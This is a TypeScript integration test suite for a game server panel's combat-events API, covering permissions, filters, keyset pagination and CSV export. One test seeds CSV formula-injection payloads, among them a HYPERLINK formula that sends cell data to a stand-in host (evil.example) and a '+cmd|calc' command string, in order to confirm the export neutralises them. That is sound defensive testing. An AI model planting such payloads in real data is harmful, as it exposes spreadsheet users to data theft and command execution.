import type { DatabaseClient } from '@squad/db';
import { combatEvents, players, roles, servers } from '@squad/db/schema';
import { and, desc, eq, inArray, sql } from 'drizzle-orm';
import { alias } from 'drizzle-orm/pg-core';
import { v7 as uuidv7 } from 'uuid';
import { afterAll, beforeAll, expect, it, vi } from 'vitest';
import { describeIfDb } from '../../../packages/db/test/helpers/describe-if.js';
import { invalidatePermissionCache } from '../src/lib/rbac.js';
import { createSession } from '../src/lib/sessions.js';
import {
  buildIntegrationApp,
  type IntegrationHarness,
  makeFakeBridge,
} from './integration/harness.js';

const STEAM_RUN_BASE = 76561198100000000n + BigInt(Date.now() % 1_000_000_000);
const OWNER_STEAM_ID = STEAM_RUN_BASE + 5_000_000n;
let steamCounter = STEAM_RUN_BASE;
function nextSteam(): bigint {
  steamCounter += 1n;
  return steamCounter;
}

async function seedRole(
  db: DatabaseClient,
  opts: { panelAccess?: boolean; combatView?: boolean } = {},
): Promise<string> {
  const id = uuidv7();
  await db.insert(roles).values({
    id,
    name: `CombatRole-${id}`,
    color: 'neutral',
    isSystemRole: false,
    panelAccess: opts.panelAccess ?? true,
    combatView: opts.combatView ?? true,
  });
  return id;
}

async function seedPlayer(
  db: DatabaseClient,
  opts: { name?: string; roleId?: string | null } = {},
): Promise<string> {
  const id = uuidv7();
  const name = opts.name ?? `Combatant-${id.slice(0, 8)}`;
  await db.insert(players).values({
    id,
    steamId64: nextSteam(),
    canonicalName: name,
    canonicalNameNormalized: name.toLowerCase(),
    roleId: opts.roleId ?? null,
  });
  return id;
}

async function seedServer(db: DatabaseClient, name: string): Promise<string> {
  const id = uuidv7();
  await db.insert(servers).values({
    id,
    displayName: name,
    slug: `${name.toLowerCase().replace(/[^a-z0-9]/g, '-')}-${id}`,
  });
  return id;
}

async function loginAs(h: IntegrationHarness, playerId: string): Promise<string> {
  invalidatePermissionCache(playerId);
  const { token } = await createSession(h.db, h.redis, {
    playerId,
    ip: null,
    userAgent: 'combat-test',
    ttlMs: 21_600_000,
  });
  return `__Host-sid=${token}`;
}

interface CombatSide {
  player_id: string;
  current_name: string;
}
interface CombatRow {
  id: number;
  eventType: string;
  serverId: string;
  matchId: string | null;
  weapon: string | null;
  damage: string | null;
  attackerKit: string | null;
  victimKit: string | null;
  victimVehicle: string | null;
  attackerVehicle: string | null;
  isTeamkill: boolean;
  occurredAt: string;
  attacker: CombatSide | null;
  victim: CombatSide | null;
}
interface ListResponse {
  rows: CombatRow[];
  nextCursor: string | null;
  approxTotal: number | null;
}

const BASE = new Date();
BASE.setUTCDate(15);
BASE.setUTCHours(12, 0, 0, 0);

describeIfDb('combat-events API (COMBAT-3)', () => {
  let h: IntegrationHarness;
  let ownerCookie: string;
  let serverA: string;
  let serverB: string;
  let sniper: string;
  let target: string;
  let medic: string;
  let matchB: string;

  beforeAll(async () => {
    h = await buildIntegrationApp({
      seedOwner: { steamId64: OWNER_STEAM_ID },
      bridge: makeFakeBridge(),
      reusePublicSchema: true,
    });
    ownerCookie = await loginAs(h, h.seed.ownerPlayerId!);

    serverA = await seedServer(h.db, 'Alpha');
    serverB = await seedServer(h.db, 'Bravo');
    sniper = await seedPlayer(h.db, { name: 'SniperWolf' });
    target = await seedPlayer(h.db, { name: 'TargetDummy' });
    medic = await seedPlayer(h.db, { name: 'FieldMedic' });

    await h.db.execute(sql`
      INSERT INTO combat_events
        (event_type, server_id, match_id, attacker_player_id, victim_player_id,
         weapon, damage, attacker_kit, is_teamkill, occurred_at)
      SELECT
        (ARRAY['death','damage','wound','revive'])[1 + (g % 4)],
        ${serverA}::uuid,
        4200,
        ${sniper}::uuid,
        ${target}::uuid,
        (ARRAY['AK-74','M4A1','M249 SAW'])[1 + (g % 3)],
        (g % 100)::numeric,
        'Rifleman',
        (g % 25 = 0),
        ${BASE.toISOString()}::timestamptz - (g * interval '1 minute')
      FROM generate_series(1, 4000) AS g
    `);

    await h.db.execute(sql`
      INSERT INTO combat_events
        (event_type, server_id, match_id, attacker_player_id, victim_player_id,
         weapon, damage, attacker_kit, is_teamkill, occurred_at)
      VALUES
        ('death', ${serverB}::uuid, 9001, ${sniper}::uuid, ${target}::uuid,
         'SVD Dragunov', 130, 'Marksman', false, ${BASE.toISOString()}::timestamptz + interval '1 hour'),
        ('death', ${serverB}::uuid, 9001, ${sniper}::uuid, ${target}::uuid,
         'SVD Dragunov', 145, 'Marksman', true, ${BASE.toISOString()}::timestamptz + interval '2 hour'),
        ('revive', ${serverB}::uuid, 9001, ${medic}::uuid, ${target}::uuid,
         NULL, NULL, 'Medic', false, ${BASE.toISOString()}::timestamptz + interval '3 hour')
    `);

    matchB = uuidv7();
    await h.db.execute(sql`
      INSERT INTO matches (id, server_id, started_at)
      VALUES (${matchB}::uuid, ${serverB}::uuid, ${BASE.toISOString()}::timestamptz)
    `);
    await h.db.execute(sql`
      UPDATE combat_events SET match_uuid = ${matchB}::uuid WHERE server_id = ${serverB}::uuid
    `);
  });

  afterAll(async () => {
    await h.db.execute(
      sql`DELETE FROM combat_events WHERE server_id IN (${serverA}::uuid, ${serverB}::uuid)`,
    );
    await h.db.execute(sql`DELETE FROM matches WHERE id = ${matchB}::uuid`);
    await h.cleanup();
  });

  async function list(qs: string, cookie = ownerCookie): Promise<ListResponse> {
    const res = await h.app.inject({
      method: 'GET',
      url: `/api/v1/combat-events${qs}`,
      headers: { cookie },
    });
    expect(res.statusCode).toBe(200);
    return res.json() as ListResponse;
  }

  it('returns 403 without combat:view even when the role has panel access', async () => {
    const gatedRole = await seedRole(h.db, { panelAccess: true, combatView: false });
    const gatedPlayer = await seedPlayer(h.db, { roleId: gatedRole });
    const gatedCookie = await loginAs(h, gatedPlayer);

    const res = await h.app.inject({
      method: 'GET',
      url: '/api/v1/combat-events',
      headers: { cookie: gatedCookie },
    });
    expect(res.statusCode).toBe(403);
    expect(res.json()).toEqual({ error: 'forbidden', required: ['combat_view'] });
  });

  it('grants access to a role that has combat:view', async () => {
    const okRole = await seedRole(h.db, { panelAccess: true, combatView: true });
    const okPlayer = await seedPlayer(h.db, { roleId: okRole });
    const okCookie = await loginAs(h, okPlayer);

    const res = await h.app.inject({
      method: 'GET',
      url: '/api/v1/combat-events?limit=1',
      headers: { cookie: okCookie },
    });
    expect(res.statusCode).toBe(200);
  });

  it('returns both sides with player_id and current_name', async () => {
    const body = await list(`?serverId=${serverB}&type=revive`);
    expect(body.rows).toHaveLength(1);
    const revive = body.rows[0];
    expect(revive?.eventType).toBe('revive');
    expect(revive?.attacker).toEqual({ player_id: medic, current_name: 'FieldMedic' });
    expect(revive?.victim).toEqual({ player_id: target, current_name: 'TargetDummy' });
    expect(revive?.weapon).toBeNull();
  });

  it('applies combined filters (player + weapon + server + period)', async () => {
    const from = new Date(BASE.getTime() + 30 * 60_000).toISOString();
    const to = new Date(BASE.getTime() + 4 * 3_600_000).toISOString();
    const body = await list(
      `?serverId=${serverB}&attackerPlayerId=${sniper}&weapon=dragunov&from=${encodeURIComponent(from)}&to=${encodeURIComponent(to)}`,
    );
    expect(body.rows).toHaveLength(2);
    expect(body.rows.every((r) => r.weapon === 'SVD Dragunov')).toBe(true);
    expect(body.rows.every((r) => r.serverId === serverB)).toBe(true);
    expect(body.approxTotal).toBe(2);
  });

  it('filters by match uuid and returns it on every row', async () => {
    const body = await list(`?matchId=${matchB}`);
    expect(body.rows).toHaveLength(3);
    expect(body.rows.every((r) => r.matchId === matchB)).toBe(true);
    expect(body.approxTotal).toBe(3);

    const unrelated = await list(`?serverId=${serverA}&limit=1`);
    expect(unrelated.rows[0]?.matchId).toBeNull();
  });

  it('exports the match uuid in the CSV match_id column', async () => {
    const res = await h.app.inject({
      method: 'GET',
      url: `/api/v1/combat-events/export?matchId=${matchB}`,
      headers: { cookie: ownerCookie },
    });
    expect(res.statusCode).toBe(200);
    const lines = res.payload.trim().split('\r\n').slice(1);
    expect(lines).toHaveLength(3);
    expect(lines.every((line) => line.split(',')[3] === matchB)).toBe(true);
  });

  it('rejects a non-uuid matchId', async () => {
    const res = await h.app.inject({
      method: 'GET',
      url: '/api/v1/combat-events?matchId=4200',
      headers: { cookie: ownerCookie },
    });
    expect(res.statusCode).toBe(400);
  });

  it('filters teamkills only', async () => {
    const body = await list(`?serverId=${serverB}&teamkillsOnly=true`);
    expect(body.rows).toHaveLength(1);
    expect(body.rows[0]?.isTeamkill).toBe(true);
    expect(body.approxTotal).toBe(1);
  });

  it('matches a player on either side via playerId', async () => {
    const body = await list(`?serverId=${serverB}&playerId=${medic}`);
    expect(body.rows).toHaveLength(1);
    expect(body.rows[0]?.attacker?.player_id).toBe(medic);
  });

  it('resolves attackerName substring against the current name', async () => {
    const body = await list(`?serverId=${serverB}&attackerName=medic`);
    expect(body.rows).toHaveLength(1);
    expect(body.rows[0]?.attacker?.current_name).toBe('FieldMedic');
  });

  it('resolves attackerName typed with a clan tag and doubled spaces', async () => {
    const body = await list(
      `?serverId=${serverB}&attackerName=${encodeURIComponent('[TAG]  Medic')}`,
    );
    expect(body.rows).toHaveLength(1);
    expect(body.rows[0]?.attacker?.current_name).toBe('FieldMedic');
  });

  it('paginates deep via keyset with correct ordering and no gaps', async () => {
    const seen: number[] = [];
    let cursor: string | null = null;
    let pages = 0;
    let prevAt = Number.POSITIVE_INFINITY;
    let prevId = Number.POSITIVE_INFINITY;

    do {
      const qs = `?serverId=${serverA}&limit=200${cursor ? `&cursor=${encodeURIComponent(cursor)}` : ''}`;
      const body: ListResponse = await list(qs);

      for (const row of body.rows) {
        const at = new Date(row.occurredAt).getTime();
        expect(at <= prevAt).toBe(true);
        if (at === prevAt) expect(row.id).toBeLessThan(prevId);
        prevAt = at;
        prevId = row.id;
        seen.push(row.id);
      }
      cursor = body.nextCursor;
      pages += 1;
      expect(pages).toBeLessThan(50);
    } while (cursor);

    expect(seen).toHaveLength(4000);
    expect(new Set(seen).size).toBe(4000);
  });

  it('reads a deep keyset page through an index in keyset order, without a sort or a scan', async () => {
    const cursorAt = BASE.toISOString();
    const cursorId = '1000000';
    const attacker = alias(players, 'attacker');
    const victim = alias(players, 'victim');
    // Mirrors the page query of GET /api/v1/combat-events (src/routes/combat-events.ts) for
    // `serverId` + `limit=200` + `cursor`: same select list, joins, keyset predicate, order, limit.
    const pageQuery = h.db
      .select({
        id: combatEvents.id,
        eventType: combatEvents.eventType,
        serverId: combatEvents.serverId,
        matchId: combatEvents.matchUuid,
        weapon: combatEvents.weapon,
        damage: combatEvents.damage,
        attackerKit: combatEvents.attackerKit,
        victimKit: combatEvents.victimKit,
        victimVehicle: combatEvents.victimVehicle,
        attackerVehicle: combatEvents.attackerVehicle,
        isTeamkill: combatEvents.isTeamkill,
        occurredAt: combatEvents.occurredAt,
        attackerId: combatEvents.attackerPlayerId,
        attackerName: attacker.canonicalName,
        victimId: combatEvents.victimPlayerId,
        victimName: victim.canonicalName,
      })
      .from(combatEvents)
      .leftJoin(attacker, eq(attacker.id, combatEvents.attackerPlayerId))
      .leftJoin(victim, eq(victim.id, combatEvents.victimPlayerId))
      .where(
        and(
          inArray(combatEvents.serverId, [serverA]),
          sql`(${combatEvents.occurredAt}, ${combatEvents.id}) < (${cursorAt}::timestamptz, ${cursorId}::bigint)`,
        ),
      )
      .orderBy(desc(combatEvents.occurredAt), desc(combatEvents.id))
      .limit(200);

    await h.db.transaction(async (tx) => {
      await tx.execute(sql`ANALYZE combat_events`);
      await tx.execute(sql`SET LOCAL enable_seqscan = off`);
      const planRows = (await tx.execute(
        sql`EXPLAIN (FORMAT TEXT) ${pageQuery}`,
      )) as unknown as Array<{ 'QUERY PLAN': string }>;
      const plan = planRows.map((row) => row['QUERY PLAN']).join('\n');
      expect(plan).toContain('_occurred_at_id_idx');
      expect(plan).not.toMatch(/Sort\s+\(/);
      expect(plan).not.toContain('Seq Scan on combat_events');
    });
  });

  it.each(['desc', 'asc'] as const)(
    'sorts globally by damage %s across cursor pages with a (damage,id) keyset (#532)',
    async (dir) => {
      const seen: Array<{ id: number; damage: number }> = [];
      let cursor: string | null = null;
      let pages = 0;
      do {
        const qs = `?serverId=${serverA}&type=damage&sort=damage&dir=${dir}&limit=100${cursor ? `&cursor=${encodeURIComponent(cursor)}` : ''}`;
        const body: ListResponse = await list(qs);
        for (const row of body.rows) seen.push({ id: row.id, damage: Number(row.damage) });
        cursor = body.nextCursor;
        pages += 1;
        expect(pages).toBeLessThan(50);
      } while (cursor);

      expect(seen).toHaveLength(1000);
      expect(new Set(seen.map((row) => row.id)).size).toBe(1000);
      const factor = dir === 'desc' ? -1 : 1;
      for (let i = 1; i < seen.length; i += 1) {
        const prev = seen[i - 1] as { id: number; damage: number };
        const cur = seen[i] as { id: number; damage: number };
        const byDamage = (cur.damage - prev.damage) * factor;
        expect(byDamage).toBeGreaterThanOrEqual(0);
        if (byDamage === 0) expect((cur.id - prev.id) * factor).toBeGreaterThan(0);
      }
      expect(seen[0]?.damage).toBe(dir === 'desc' ? 97 : 1);
    },
  );

  it('rejects a time cursor on a damage-sorted request and an unknown sort', async () => {
    const first = await list(`?serverId=${serverA}&limit=10`);
    const timeCursor = encodeURIComponent(first.nextCursor ?? '');
    const mismatched = await h.app.inject({
      method: 'GET',
      url: `/api/v1/combat-events?serverId=${serverA}&sort=damage&cursor=${timeCursor}`,
      headers: { cookie: ownerCookie },
    });
    expect(mismatched.statusCode).toBe(400);
    const unknown = await h.app.inject({
      method: 'GET',
      url: '/api/v1/combat-events?sort=weapon',
      headers: { cookie: ownerCookie },
    });
    expect(unknown.statusCode).toBe(400);
  });

  it('excludes teamkills with excludeTeamkills=true and counts them exactly (#537)', async () => {
    const all = await list(`?serverId=${serverA}&type=death&limit=1`);
    const enemyKills = await list(
      `?serverId=${serverA}&type=death&excludeTeamkills=true&limit=200`,
    );
    expect(all.approxTotal).toBe(1000);
    expect(enemyKills.approxTotal).toBe(960);
    expect(enemyKills.rows.every((row) => row.isTeamkill === false)).toBe(true);
  });

  it('counts approxTotal on the first page only, not on cursor pages (#144)', async () => {
    const first = await list(`?serverId=${serverA}&type=death&limit=10`);
    expect(first.approxTotal).toBe(1000);
    expect(first.nextCursor).not.toBeNull();
    const second = await list(
      `?serverId=${serverA}&type=death&limit=10&cursor=${encodeURIComponent(first.nextCursor ?? '')}`,
    );
    expect(second.rows).toHaveLength(10);
    expect(second.approxTotal).toBeNull();
  });

  it('reports an exact approxTotal when filters are active', async () => {
    const body = await list(`?serverId=${serverA}&type=death`);
    expect(body.approxTotal).toBe(1000);
  });

  it('reports no total for a filtered list whose count times out instead of the unfiltered estimate', async () => {
    const countTimeout = vi
      .spyOn(h.app.db, 'transaction')
      .mockRejectedValueOnce(new Error('canceling statement due to statement timeout'));
    try {
      const body = await list(`?serverId=${serverA}&type=death`);
      expect(countTimeout).toHaveBeenCalledTimes(1);
      expect(body.rows.length).toBeGreaterThan(0);
      expect(body.approxTotal).toBeNull();
    } finally {
      countTimeout.mockRestore();
    }
  });

  it('streams a CSV export with header and all matching rows', async () => {
    const res = await h.app.inject({
      method: 'GET',
      url: `/api/v1/combat-events/export?serverId=${serverA}&type=death`,
      headers: { cookie: ownerCookie },
    });
    expect(res.statusCode).toBe(200);
    expect(res.headers['content-type']).toContain('text/csv');
    expect(res.headers['content-disposition']).toContain('attachment');

    const lines = res.payload.trim().split('\r\n');
    expect(lines[0]).toBe(
      'id,event_type,server_id,match_id,occurred_at,attacker_player_id,attacker_name,victim_player_id,victim_name,victim_vehicle,attacker_vehicle,weapon,damage,attacker_kit,victim_kit,is_teamkill',
    );
    expect(lines).toHaveLength(1001);
    expect(lines[1]).toContain('death');
    expect(lines[1]).toContain('SniperWolf');
    expect(lines[1]).toContain('TargetDummy');
  });

  // A player picks their own nickname; the export must not hand
  // it to a spreadsheet as a formula.
  it('defuses formula-looking nicknames and weapons in the CSV export', async () => {
    const server = await seedServer(h.db, 'CombatCsvSrv');
    const formulaName = '=HYPERLINK("http://evil.example/?"&A1,"x")';
    const attacker = await seedPlayer(h.db, { name: formulaName });
    const victim = await seedPlayer(h.db, { name: '@SUM(A1:A9)' });
    await h.db.execute(sql`
      INSERT INTO combat_events
        (event_type, server_id, attacker_player_id, victim_player_id, weapon, attacker_kit, occurred_at)
      VALUES
        ('death', ${server}::uuid, ${attacker}::uuid, ${victim}::uuid,
         '+cmd|calc', '-kit', ${BASE.toISOString()}::timestamptz)
    `);

    const res = await h.app.inject({
      method: 'GET',
      url: `/api/v1/combat-events/export?serverId=${server}`,
      headers: { cookie: ownerCookie },
    });
    expect(res.statusCode).toBe(200);
    const row = res.payload.trim().split('\r\n')[1] ?? '';
    expect(row).toContain(`"'=HYPERLINK(""http://evil.example/?""&A1,""x"")"`);
    expect(row).toContain(`"'@SUM(A1:A9)"`);
    expect(row).toContain(`"'+cmd|calc"`);
    expect(row).toContain(`"'-kit"`);
    expect(row).not.toMatch(/(^|,)[=+@-][^0-9]/);
  });

  it('returns the kits of both sides in the list and the CSV export', async () => {
    const server = await seedServer(h.db, 'CombatKitSrv');
    await h.db.execute(sql`
      INSERT INTO combat_events
        (event_type, server_id, attacker_player_id, victim_player_id, weapon, attacker_kit, victim_kit, occurred_at)
      VALUES
        ('death', ${server}::uuid, ${sniper}::uuid, ${target}::uuid, 'BP_AK74M',
         'RU_Medic_01', 'BP_Soldier_ADF_MachineGunner', ${BASE.toISOString()}::timestamptz)
    `);

    const body = await list(`?serverId=${server}`);
    expect(body.rows[0]).toMatchObject({
      attackerKit: 'RU_Medic_01',
      victimKit: 'BP_Soldier_ADF_MachineGunner',
    });

    const res = await h.app.inject({
      method: 'GET',
      url: `/api/v1/combat-events/export?serverId=${server}`,
      headers: { cookie: ownerCookie },
    });
    expect(res.payload.trim().split('\r\n')[1]).toContain(
      ',RU_Medic_01,BP_Soldier_ADF_MachineGunner,false',
    );
  });

  it('returns vehicle_destroyed rows with a null victim player and the raw asset id', async () => {
    await h.db.execute(sql`
      INSERT INTO combat_events
        (event_type, server_id, match_id, attacker_player_id, victim_player_id,
         victim_vehicle, attacker_vehicle, weapon, occurred_at)
      VALUES
        ('vehicle_destroyed', ${serverB}::uuid, 9001, ${sniper}::uuid, NULL,
         'T72B3', 'BTR82A', 'BP_Projectile_HEAT', ${BASE.toISOString()}::timestamptz + interval '5 hour')
    `);
    const body = await list(`?serverId=${serverB}&type=vehicle_destroyed`);
    expect(body.rows).toHaveLength(1);
    const row = body.rows[0];
    expect(row?.eventType).toBe('vehicle_destroyed');
    expect(row?.victim).toBeNull();
    expect(row?.victimVehicle).toBe('T72B3');
    expect(row?.attackerVehicle).toBe('BTR82A');
    expect(row?.attacker?.player_id).toBe(sniper);
  });

  it('rejects an unauthenticated request', async () => {
    const res = await h.app.inject({ method: 'GET', url: '/api/v1/combat-events' });
    expect(res.statusCode).toBe(401);
  });

  it('rejects an invalid cursor', async () => {
    const res = await h.app.inject({
      method: 'GET',
      url: '/api/v1/combat-events?cursor=not-a-valid-cursor',
      headers: { cookie: ownerCookie },
    });
    expect(res.statusCode).toBe(400);
  });
});
